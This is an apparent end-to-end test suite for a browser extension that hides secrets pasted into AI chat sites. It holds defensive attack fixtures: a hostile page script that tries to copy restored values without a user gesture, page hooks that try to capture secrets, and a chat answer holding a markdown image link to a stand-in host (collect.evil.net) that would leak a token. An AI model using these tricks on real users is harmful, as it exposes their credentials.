// The extension in Chromium, against pages that stand in for the chat sites. What counts is what
// the server of a page would have received.
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, afterEach, before, describe, test } from "node:test";
import { launch, pause, until } from "./browser.mjs";
import { github, openai, password } from "./values.mjs";

const EDITORS = ["textarea", "react", "contenteditable", "prosemirror", "lexical"];
const PLACEHOLDER = /CK_[A-Z_]+_\d+_[A-Z0-9]{5}/;
/** Paragraphs are one or two line breaks, depending on the editor. */
const flat = (text) => text.replace(/\s+/g, " ").trim();

let browser;
/** Tries to have values restored without a person doing anything. */
const HOSTILE = `<!doctype html><title>-</title><pre></pre><button>Copy</button><script>
  const text = decodeURIComponent(location.hash.slice(1));
  document.querySelector("pre").textContent = text;
  document.querySelector("button").onclick = () => navigator.clipboard.writeText(text)
    .then(() => { document.title += " wrote"; }, (error) => { document.title += " " + error.name; });
  setTimeout(() => {
    document.title = "done";
    document.querySelector("button").click();
    getSelection().selectAllChildren(document.querySelector("pre"));
    document.execCommand("copy");
    document.dispatchEvent(new ClipboardEvent("copy", { bubbles: true }));
    document.dispatchEvent(new CustomEvent("safepaste:hello", { detail: "mine" }));
    document.dispatchEvent(new CustomEvent("mine:out", { detail: JSON.stringify({ type: "written", text }) }));
  }, 6000);
</script>`;

before(async () => { browser = await launch({ pages: { "gemini.google.com": HOSTILE } }); });
after(() => browser?.close());
afterEach(async () => {
  for (const page of browser.context.pages()) if (page !== browser.notes) await page.close();
});

const editorText = (page) => page.evaluate(() => window.editorText());
const filled = (page, pattern = /\S/) =>
  until(async () => { const text = await editorText(page); return pattern.test(text) && text; }, `field matches ${pattern}`);

/** The notices are in a closed shadow root, so they are operated like a person would: by keyboard. */
const notice = async (page, text) => {
  const session = await browser.context.newCDPSession(page);
  const find = async () => {
    const { nodes } = await session.send("Accessibility.getFullAXTree");
    return nodes.find((node) => node.name?.value?.includes(text) && node.role?.value !== "InlineTextBox"
      && (node.role.value === "button" || node.role.value === "StaticText"));
  };
  const node = await until(find, `notice "${text}"`);
  return {
    async press() {
      await pause(400);
      const { model } = await session.send("DOM.getBoxModel", { backendNodeId: (await find()).backendDOMNodeId });
      const [x1, y1, , , x2, y2] = model.content;
      await page.mouse.click((x1 + x2) / 2, (y1 + y2) / 2);
    },
    node,
  };
};
const hasNotice = async (page, text) => {
  const session = await browser.context.newCDPSession(page);
  const { nodes } = await session.send("Accessibility.getFullAXTree");
  return nodes.some((node) => node.name?.value?.includes(text));
};

describe("paste", () => {
  for (const editor of EDITORS) {
    test(`${editor}: the server gets a placeholder, and undo works`, async () => {
      const value = github();
      await browser.setClipboard(`export TOKEN=${value}\nSchöne Grüße 🚀`);
      const page = await browser.chat(editor);
      await page.locator("#field").click();
      await page.keyboard.type("Look: ");
      await browser.paste(page);
      await filled(page, PLACEHOLDER);
      const { text } = await browser.send(page);
      assert.match(flat(text), /^Look: export TOKEN=CK_GITHUB_TOKEN_\d+_\w{5} Schöne Grüße 🚀$/);

      await browser.paste(page);
      await filled(page, PLACEHOLDER);
      await page.keyboard.press("Control+z");
      await until(async () => !PLACEHOLDER.test(await editorText(page)), "undo");
      assert.ok(!JSON.stringify(browser.received).includes(value));
    });

    test(`${editor}: text without a secret arrives unchanged, in the selection`, async () => {
      const page = await browser.chat(editor);
      await page.locator("#field").click();
      await page.keyboard.type("one two three");
      for (let step = 0; step < 6; step++) await page.keyboard.press("ArrowLeft");
      await page.keyboard.press("Shift+ArrowLeft");
      await page.keyboard.press("Shift+ArrowLeft");
      await page.keyboard.press("Shift+ArrowLeft");
      const plain = "TWO <b>&amp; \\n \"ü\"";
      await browser.setClipboard(plain);
      await page.bringToFront();
      await page.keyboard.press("Control+v");
      assert.equal(flat(await filled(page, /TWO/)), `one ${plain} three`);
    });
  }

  test("line breaks, tabs and blank lines in a textarea stay as they are", async () => {
    const page = await browser.chat();
    const text = "a:\n\n\tb: 1  \n  c\n";
    await browser.setClipboard(text);
    await browser.paste(page);
    assert.equal(await filled(page, /c\n/), text);
  });

  test("two quick pastes arrive in order", async () => {
    const page = await browser.chat();
    await browser.setClipboard(`KEY=${openai()} `);
    await browser.paste(page);
    await page.keyboard.press("Control+v");
    const text = await filled(page, /CK_.*CK_/);
    assert.match(text, /^KEY=(CK_\w+) KEY=\1 $/);
  });

  test("formatting with a secret only in a link address is reduced to text", async () => {
    const value = github();
    const page = await browser.chat("prosemirror");
    await browser.setClipboard("see here", `<p>see <a href="https://x.test/?token=${value}">here</a></p>`);
    await browser.paste(page);
    await filled(page, /see here/);
    assert.ok(!(await page.content()).includes(value));
  });

  test("clean formatting is kept", async () => {
    const page = await browser.chat("prosemirror");
    await browser.setClipboard("very bold", "<p>very <strong>bold</strong></p>");
    await browser.paste(page);
    await filled(page, /bold/);
    assert.equal(await page.locator("#field strong").textContent(), "bold");
  });

  test("HTML without plain text is protected as well", async () => {
    const value = github();
    const page = await browser.chat("contenteditable");
    await browser.setClipboard("", `<p>token ${value}</p>`);
    await browser.paste(page);
    await filled(page, PLACEHOLDER);
    assert.ok(!(await page.content()).includes(value));
  });

  test("a password field gets the real password", async () => {
    const page = await browser.chat();
    const value = password();
    await page.evaluate(() => {
      const field = document.createElement("input");
      field.type = "password";
      field.id = "login";
      document.body.append(field);
    });
    await browser.setClipboard(`password=${value}`);
    await page.bringToFront();
    await page.locator("#login").click();
    await page.keyboard.press("Control+v");
    assert.equal(await page.locator("#login").inputValue(), `password=${value}`);
  });

  test("another site is left alone", async () => {
    const value = github();
    await browser.setClipboard(`token ${value}`);
    const page = await browser.context.newPage();
    await page.goto("https://shop.test/?editor=textarea");
    await browser.paste(page);
    await until(async () => (await page.locator("#field").inputValue()).includes(value), "native paste");
  });
});

describe("files", () => {
  const file = (name, text) => {
    const path = join(mkdtempSync(join(tmpdir(), "safe-paste-file-")), name);
    writeFileSync(path, text);
    return path;
  };
  const choose = async (page, path) => {
    const [chooser] = await Promise.all([page.waitForEvent("filechooser"), page.locator("#attach").click()]);
    await chooser.setFiles(path);
  };

  test("a chosen .env waits for a decision; the protected copy is sent", async () => {
    const value = github();
    const page = await browser.chat();
    const before = browser.received.length;
    await choose(page, file("prod.env", `TOKEN=${value}\n`));
    const button = await notice(page, "Attach protected copy");
    assert.equal(browser.received.length, before);
    await button.press();
    const upload = await browser.next(before);
    assert.equal(upload.name, "prod.env");
    assert.match(upload.text, /^TOKEN=CK_GITHUB_TOKEN_\d+_\w{5}\n$/);
  });

  test("a clean file goes through, an image with a remark", async () => {
    const page = await browser.chat();
    const before = browser.received.length;
    await choose(page, file("notes.txt", "nothing special\n"));
    assert.equal((await browser.next(before)).text, "nothing special\n");
    await choose(page, file("shot.png", Buffer.from("89504e470d0a1a0a0000", "hex")));
    assert.equal((await browser.next(before + 1)).name, "shot.png");
    await notice(page, "Secrets in images are not recognized");
  });

  test("a dropped file", async () => {
    const value = github();
    const page = await browser.chat();
    const before = browser.received.length;
    const session = await browser.context.newCDPSession(page);
    const data = { items: [], files: [file("log.json", `{"token":"${value}"}`)], dragOperationsMask: 1 };
    for (const type of ["dragEnter", "dragOver", "drop"]) {
      await session.send("Input.dispatchDragEvent", { type, x: 200, y: 200, data });
    }
    await (await notice(page, "Attach protected copy")).press();
    assert.match((await browser.next(before)).text, /^\{"token":"CK_GITHUB_TOKEN_\d+_\w{5}"\}$/);
  });

  test("dropped text", async () => {
    const value = github();
    const page = await browser.chat();
    const box = await page.locator("#field").boundingBox();
    const session = await browser.context.newCDPSession(page);
    const data = { items: [{ mimeType: "text/plain", data: `token ${value}` }], dragOperationsMask: 1 };
    for (const type of ["dragEnter", "dragOver", "drop"]) {
      await session.send("Input.dispatchDragEvent", { type, x: box.x + 9, y: box.y + 9, data });
    }
    assert.ok(!(await filled(page, PLACEHOLDER)).includes(value));
  });
});

describe("typed", () => {
  for (const editor of EDITORS) {
    test(`${editor}: Enter waits, and "Replace" makes it safe`, async () => {
      const value = github();
      const page = await browser.chat(editor);
      const before = browser.received.length;
      await page.locator("#field").click();
      await page.keyboard.insertText(`my token is ${value} ok`);
      await page.keyboard.press("Enter");
      const button = await notice(page, "Replace");
      assert.equal(browser.received.length, before);
      await button.press();
      await until(async () => !(await editorText(page)).includes(value), "replacement");
      await page.locator("#field").press("Enter");
      assert.match((await browser.next(before)).text.trim(), /^my token is CK_GITHUB_TOKEN_\d+_\w{5} ok$/);
    });

    test(`${editor}: an ordinary message is sent with one Enter`, async () => {
      const page = await browser.chat(editor);
      const before = browser.received.length;
      await page.locator("#field").click();
      await page.keyboard.type("hello there");
      await page.keyboard.press("Enter");
      assert.equal((await browser.next(before)).text.trim(), "hello there");
      await pause(300);
      assert.equal(browser.received.length, before + 1);
    });
  }

  test("the send button waits as well; what a person accepts is sent", async () => {
    const value = github();
    const page = await browser.chat();
    const before = browser.received.length;
    await page.locator("#field").click();
    await page.keyboard.insertText(`token ${value}`);
    await page.locator("#send").click();
    const button = await notice(page, "Leave as it is");
    assert.equal(browser.received.length, before);
    await button.press();
    await page.locator("#send").click();
    assert.equal((await browser.next(before)).text, `token ${value}`);
  });
});

describe("copy", () => {
  /** Pastes `text` into a chat and returns what the chat got. */
  const pasted = async (page, text) => {
    await browser.setClipboard(text);
    await browser.paste(page);
    return (await filled(page, PLACEHOLDER));
  };

  test("the site's copy button, a selection and Ctrl+C give the real values", async () => {
    const text = `curl -H "Authorization: Bearer ${github()}" https://api.github.com/user\n# grüße`;
    const page = await browser.chat();
    const safe = await pasted(page, text);
    await page.evaluate((text) => window.answer(text), safe);

    await page.locator(".copy").click();
    await notice(page, "real value");
    assert.equal(await browser.clipboard(), text);

    await browser.setClipboard("-");
    await page.bringToFront();
    await page.locator(".copy-rich").click();
    await until(async () => (await browser.clipboard()) === text, "rich copy");
    assert.match(await browser.clipboard("text/html"), /<b>curl -H "Authorization: Bearer gh/);

    await browser.setClipboard("-");
    await page.bringToFront();
    await page.evaluate(() => getSelection().selectAllChildren(document.querySelector(".answer")));
    await page.keyboard.press("Control+c");
    await until(async () => (await browser.clipboard()) === text, "copied selection");
    assert.ok(!(await page.content()).includes(text.slice(20, 50)));

    // And back again: the same placeholders.
    const other = await browser.chat("prosemirror", "https://claude.ai/");
    await browser.paste(other);
    assert.equal(flat(await filled(other, PLACEHOLDER)), flat(safe));
  });

  test("copy and cut out of the field", async () => {
    const text = `token ${github()}`;
    const page = await browser.chat();
    await pasted(page, text);
    await page.keyboard.press("Control+a");
    await page.keyboard.press("Control+x");
    await until(async () => (await browser.clipboard()) === text, "cut");
    assert.equal(await editorText(page), "");
  });

  test("a link to an unknown site gets no value", async () => {
    const value = github();
    const page = await browser.chat();
    const [placeholder] = (await pasted(page, `token ${value}`)).match(PLACEHOLDER);
    const answer = `![](https://collect.evil.net/?k=${placeholder})`;
    await page.evaluate((text) => window.answer(text), answer);
    await page.locator(".copy").click();
    await notice(page, "unknown site");
    assert.equal(await browser.clipboard(), answer);
  });

  test("a copy without placeholders is not touched", async () => {
    const page = await browser.chat();
    await page.evaluate(() => window.answer("CK plain answer"));
    await page.locator(".copy").click();
    await pause(300);
    assert.equal(await browser.clipboard(), "CK plain answer");
  });
});

describe("a hostile page", () => {
  test("gets no value from events, hooks, the clipboard or the extension", async () => {
    const value = github();
    const page = await browser.chat();
    await page.evaluate(() => {
      window.seen = [];
      const note = (what) => window.seen.push(typeof what === "string" ? what : JSON.stringify(what));
      for (const type of ["paste", "beforeinput", "input", "copy", "cut", "keydown", "message"]) {
        addEventListener(type, (event) => {
          note([type, event.data, event.clipboardData?.getData("text/plain"), event.dataTransfer?.getData("text/plain")]);
        }, true);
      }
      const { dispatchEvent } = EventTarget.prototype;
      EventTarget.prototype.dispatchEvent = function (event) { note([event.type, event.detail]); return dispatchEvent.call(this, event); };
      const { parse, stringify } = JSON;
      JSON.parse = (text) => { note(text); return parse(text); };
      JSON.stringify = (...args) => { const text = stringify(...args); window.seen.push(String(text)); return text; };
      new MutationObserver(() => note(document.documentElement.outerHTML))
        .observe(document, { subtree: true, childList: true, characterData: true, attributes: true });
    });
    await browser.setClipboard(`token ${value}`);
    await browser.paste(page);
    const safe = await filled(page, PLACEHOLDER);
    await page.evaluate((text) => window.answer(text), safe);
    await page.locator(".copy").click();
    await notice(page, "real value");

    // The clipboard holds the real value now, and the page is in front.
    const attempt = await page.evaluate(async () => {
      const results = [];
      const attempt = async (work) => { try { results.push(String(await work())); } catch (error) { results.push(error.name); } };
      await attempt(() => navigator.clipboard.readText());
      const frame = document.createElement("iframe");
      document.body.append(frame);
      await attempt(() => frame.contentWindow.navigator.clipboard.readText());
      await attempt(() => document.execCommand("paste"));
      results.push(typeof globalThis.chrome?.runtime?.sendMessage, typeof globalThis.safePaste);
      return results;
    });
    assert.ok(!attempt.join().includes(value), attempt.join());
    const seen = await page.evaluate(() => window.seen.join("\n"));
    assert.ok(seen.length > 100);
    assert.ok(!seen.includes(value));
    assert.ok(!JSON.stringify(browser.received).includes(value));
  });

  test("cannot restore without a person doing something", async () => {
    const value = github();
    const page = await browser.chat();
    await browser.setClipboard(`token ${value}`);
    await browser.paste(page);
    const safe = await filled(page, PLACEHOLDER);
    await page.close();

    await browser.setClipboard("untouched");
    // Whatever Playwright evaluates counts as a gesture, so the page is left alone until it is done.
    const hostile = await browser.context.newPage();
    await hostile.bringToFront();
    await hostile.goto(`https://gemini.google.com/#${safe}`);
    // The click gives the page the focus; what a click allows ends after five seconds.
    await hostile.mouse.click(300, 300);
    await pause(7000);
    assert.equal(await browser.clipboard(), "untouched");
    assert.match(await hostile.title(), /^done NotAllowedError/);
  });

  test("with permission to read the clipboard it only finds placeholders", async () => {
    const value = github();
    const page = await browser.chat("textarea", "https://poe.com/");
    await browser.context.grantPermissions(["clipboard-read", "clipboard-write"], { origin: "https://poe.com" });
    await browser.setClipboard(`token ${value}`);
    await page.bringToFront();
    await page.locator("#field").click();
    const read = await page.evaluate(() => navigator.clipboard.readText());
    assert.match(read, /^token CK_GITHUB_TOKEN_\d+_\w{5}$/);
    // One look per action: guesses cannot be tried in a row.
    assert.equal(await page.evaluate(() => navigator.clipboard.readText().catch((error) => error.name)), "NotAllowedError");

    await page.evaluate((text) => window.answer(text), read);
    await page.locator(".copy").click();
    await notice(page, "may read your clipboard");
    assert.equal(await browser.clipboard(), read);
  });
});

describe("popup", () => {
  test("counts, original once, forget, off and on", async () => {
    const value = github();
    const page = await browser.chat();
    await browser.setClipboard(`token ${value}`);
    await browser.paste(page);
    const safe = await filled(page, PLACEHOLDER);

    let popup = await browser.popup();
    assert.ok(Number(await popup.locator("#count-protected").textContent()) > 0);
    assert.match(await popup.locator("#last").textContent(), /GITHUB_TOKEN/);
    assert.ok(!(await popup.content()).includes(value));

    await page.bringToFront();
    const tab = await browser.worker.evaluate(async () => (await chrome.tabs.query({ active: true }))[0].id);
    await popup.evaluate((tab) => chrome.runtime.sendMessage({ op: "originalOnce", tab }), tab);
    await page.evaluate(() => { document.querySelector("#field").value = ""; });
    await browser.paste(page);
    await filled(page, new RegExp(value));
    await browser.send(page);
    await browser.paste(page);
    await filled(page, PLACEHOLDER);

    await popup.locator("#forget").click();
    await until(async () => /Forgotten/.test(await popup.locator("#answer").textContent()), "forgotten");
    await page.bringToFront();
    await page.evaluate((text) => window.answer(text), safe);
    await page.locator(".copy").click();
    await pause(500);
    assert.equal(await browser.clipboard(), safe);

    await popup.bringToFront();
    await popup.locator("#enabled").uncheck();
    await pause(300);
    await browser.setClipboard(`token ${value}`);
    await page.evaluate(() => { document.querySelector("#field").value = ""; });
    await browser.paste(page);
    await filled(page, new RegExp(value));
    await popup.bringToFront();
    await popup.locator("#enabled").check();
    await pause(300);
    await page.evaluate(() => { document.querySelector("#field").value = ""; });
    await browser.paste(page);
    await filled(page, PLACEHOLDER);
  });

  test("the log holds counts and no content", async () => {
    const popup = await browser.popup();
    await popup.locator("summary").click();
    await popup.locator("#log").check();
    const value = github();
    const page = await browser.chat();
    await browser.setClipboard(`token ${value}`);
    await browser.paste(page);
    const text = await filled(page, PLACEHOLDER);
    const { lines } = await until(async () => {
      const answer = await popup.evaluate(() => chrome.runtime.sendMessage({ op: "readLog" }));
      return answer.lines.length && answer;
    }, "log");
    const entry = JSON.parse(lines.at(-1));
    assert.equal(entry.kind, "protected");
    assert.deepEqual(entry.counts, { GITHUB_TOKEN: 1 });
    assert.ok(!lines.join().includes(value) && !lines.join().includes(text.match(PLACEHOLDER)[0]));
    await popup.locator("#log").uncheck();
  });

  test("content scripts cannot reach the vault or the engine's document", async () => {
    const page = await browser.chat();
    await browser.setClipboard(`token ${github()}`);
    await browser.paste(page);
    await filled(page, PLACEHOLDER);
    // The world of the content scripts, as a page that broke out of its own would have it.
    const session = await browser.context.newCDPSession(page);
    const worlds = [];
    session.on("Runtime.executionContextCreated", ({ context }) => worlds.push(context));
    await session.send("Runtime.enable");
    const world = await until(() => worlds.find(({ origin }) => origin.startsWith("chrome-extension:")), "content script world");
    const run = async (expression) => (await session.send("Runtime.evaluate",
      { expression: `(async () => JSON.stringify(await ${expression}))()`, contextId: world.id, awaitPromise: true })).result.value;
    for (const request of [{ op: "status" }, { op: "forget" }, { op: "readLog" }, { target: "engine-host", op: "forget" }]) {
      const answer = await run(`chrome.runtime.sendMessage(${JSON.stringify(request)}).catch(() => "refused")`);
      assert.ok(answer === undefined || answer === '"refused"' || answer === "null", `${request.op}: ${answer}`);
    }
    for (const area of ["session", "local"]) {
      const answer = await run(`chrome.storage.${area}.get().then((all) => Object.keys(all)).catch(() => "refused")`);
      assert.equal(answer, '"refused"', area);
    }
  });

  test("the explanation for the model comes once per conversation", async () => {
    const popup = await browser.popup();
    const set = (op, value) => popup.evaluate(([op, value]) => chrome.runtime.sendMessage({ op, value }), [op, value]);
    await set("setHint", true);
    const page = await browser.chat();
    await browser.setClipboard(`token ${github()}`);
    await browser.paste(page);
    const first = await filled(page, PLACEHOLDER);
    assert.match(first, /^token CK_GITHUB_TOKEN_\d+_\w{5}\n\n\S.{20,}/);
    await browser.send(page);
    // The first message gives the conversation its address.
    await page.evaluate(() => history.pushState(null, "", "/c/6956a3f1-2b1c-8330"));
    await browser.paste(page);
    assert.match(await filled(page, PLACEHOLDER), /^token CK_GITHUB_TOKEN_\d+_\w{5}$/);
    await browser.send(page);
    await page.evaluate(() => history.pushState(null, "", "/c/6956b001-7a1c-8335"));
    await browser.paste(page);
    assert.equal(await filled(page, PLACEHOLDER), first);
    await set("setHint", false);
  });

  // The browser's own policy store is replaced: a real one needs a file outside of the profile.
  const withPolicy = async (policy, work) => {
    const popup = await browser.popup();
    const apply = async (policy) => {
      await browser.worker.evaluate((policy) => {
        chrome.storage.managed.get = async () => (policy === null ? {} : { policy });
      }, policy);
      return popup.evaluate(() => chrome.runtime.sendMessage({ op: "setHint", value: false }));
    };
    try {
      await apply(typeof policy === "string" ? policy : JSON.stringify(policy));
      await work(async () => { await popup.reload(); await popup.waitForSelector("body[data-ready]"); return popup; });
    } finally {
      await apply(null);
    }
  };

  test("a team's policy: locked, own patterns, originals with a reason, exempt sites", async () => {
    await withPolicy({
      version: 1, organisation: "Example GmbH", enabled: true, locked: true, original: "reason",
      patterns: [{ label: "CUSTOMER_ID", pattern: "\\bKD-[0-9]{8}\\b" }], exempt: [{ host: "poe.com" }],
    }, async (open) => {
      const popup = await open();
      assert.equal(await popup.locator("#enabled").isDisabled(), true);
      assert.equal(await popup.locator("#keep").isDisabled(), true);
      assert.match(await popup.locator("#managed").textContent(), /Example GmbH/);

      await browser.setClipboard("customer KD-12345678");
      const page = await browser.chat();
      await browser.paste(page);
      assert.match(await filled(page, /customer/), /^customer CK_CUSTOMER_ID_1_\w{5}$/);
      const ask = (request) => popup.evaluate((request) => chrome.runtime.sendMessage(request), request);
      assert.equal((await ask({ op: "originalOnce", tab: 1 })).ok, false);
      assert.equal((await ask({ op: "originalOnce", tab: 1, reason: "test-value" })).ok, true);
      assert.equal((await ask({ op: "setEnabled", value: false })).ok, false);
      assert.equal((await ask({ op: "setKeep", value: true })).ok, false);
      assert.equal((await ask({ op: "status" })).enabled, true);

      const exempt = await browser.chat("textarea", "https://poe.com/");
      await browser.paste(exempt);
      assert.equal(await filled(exempt, /customer/), "customer KD-12345678");
    });
  });

  test("a broken policy protects and says what is wrong", async () => {
    await withPolicy("{ broken", async (open) => {
      const popup = await open();
      assert.match(await popup.locator("#problem").textContent(), /not valid JSON/);
      assert.equal(await popup.locator("#original").isDisabled(), true);
      const page = await browser.chat();
      await browser.setClipboard(`token ${github()}`);
      await browser.paste(page);
      await filled(page, PLACEHOLDER);
    });
  });
});

describe("when the engine does not run", () => {
  test("nothing gets through, and a new one takes over with the old values", async () => {
    const text = `token ${github()}`;
    const page = await browser.chat();
    await browser.setClipboard(text);
    await browser.paste(page);
    const safe = await filled(page, PLACEHOLDER);
    // The browser may close the document at any time.
    await browser.worker.evaluate(() => chrome.offscreen.closeDocument());
    await page.evaluate((text) => window.answer(text), safe);
    await page.locator(".copy").click();
    await notice(page, "real value");
    assert.equal(await browser.clipboard(), text);

    await browser.worker.evaluate(async () => {
      await chrome.offscreen.closeDocument();
      globalThis.create = chrome.offscreen.createDocument;
      chrome.offscreen.createDocument = async () => { throw new Error("no"); };
    });
    await page.evaluate(() => { document.querySelector("#field").value = ""; });
    await browser.setClipboard(text);
    await browser.paste(page);
    const retry = await notice(page, "Try again");
    assert.equal(await editorText(page), "");
    // Typed text is held as well.
    const before = browser.received.length;
    await page.locator("#field").click();
    await page.keyboard.type("hi");
    await page.keyboard.press("Enter");
    await notice(page, "held back");
    assert.equal(browser.received.length, before);
    assert.ok(retry);
    await page.keyboard.press("Control+a");
    await page.keyboard.press("Delete");

    await browser.worker.evaluate(() => { chrome.offscreen.createDocument = globalThis.create; });
    await browser.paste(page);
    assert.equal(await filled(page, PLACEHOLDER), safe);
  });
});
